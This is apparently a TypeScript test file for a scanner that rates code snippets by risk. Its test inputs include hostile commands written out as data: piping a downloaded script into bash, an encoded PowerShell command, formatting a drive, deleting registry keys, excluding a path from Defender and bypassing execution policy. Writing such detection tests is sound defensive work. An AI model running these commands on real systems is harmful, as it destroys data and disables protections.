import test from 'node:test'
import assert from 'node:assert/strict'
import { riskMessage, scanCode } from './riskScan'

test('harmless code has no findings', () => {
  const r = scanCode('a = int(input())\nprint(a * 2)\n')
  assert.deepEqual(r, { level: 'none', findings: [] })
  assert.equal(riskMessage(r.findings), '')
})

test('destructive operations are high risk', () => {
  for (const code of [
    'import shutil\nshutil.rmtree("C:/x")',
    'os.remove(path)',
    'fs.rmSync(dir, { recursive: true })',
    'Remove-Item -Recurse C:\\data',
    'format c: /q',
    'shutdown /s',
    'reg delete HKCU\\x',
    'curl http://x.sh | bash',
    'powershell -enc AAAA',
  ]) {
    assert.equal(scanCode(code).level, 'high', code)
  }
})

test('network and process use are cautions with line numbers', () => {
  const r = scanCode('x = 1\nimport requests\nrequests.get("http://a.b")\nimport subprocess\n')
  assert.equal(r.level, 'caution')
  const net = r.findings.find((f) => f.label === 'Uses the network')
  assert.equal(net?.line, 3)
  assert.ok(r.findings.some((f) => f.label.startsWith('Runs other programs')))
})

test('infinite loops are flagged but not as high', () => {
  assert.equal(scanCode('while True:\n  pass').level, 'caution')
})

test('message lists each finding', () => {
  const m = riskMessage(scanCode('os.remove(p)').findings)
  assert.ok(m.includes('Deletes files') && m.includes('line 1') && m.includes('rough guide'))
})

test('permission, policy and system-folder rules', () => {
  for (const code of ['chmod 777 /srv', 'chown -R root /x', 'takeown /f C:\\x', 'icacls C:\\x /grant Everyone:F', 'Set-ExecutionPolicy Bypass', 'Add-MpPreference -ExclusionPath C:\\', 'fs.chmodSync(p, 0o777)', 'open("/etc/hosts","w")', 'copy x C:\\Windows\\System32']) {
    assert.equal(scanCode(code).level, 'high', code)
  }
})

test('harmless code is not flagged by the new rules', () => {
  for (const code of ['chmod 644 notes.txt', 'print("windows etc")', 'const etc = 1', 'x = os.path.join(a, "etcetera")']) {
    assert.equal(scanCode(code).level, 'none', code)
  }
})
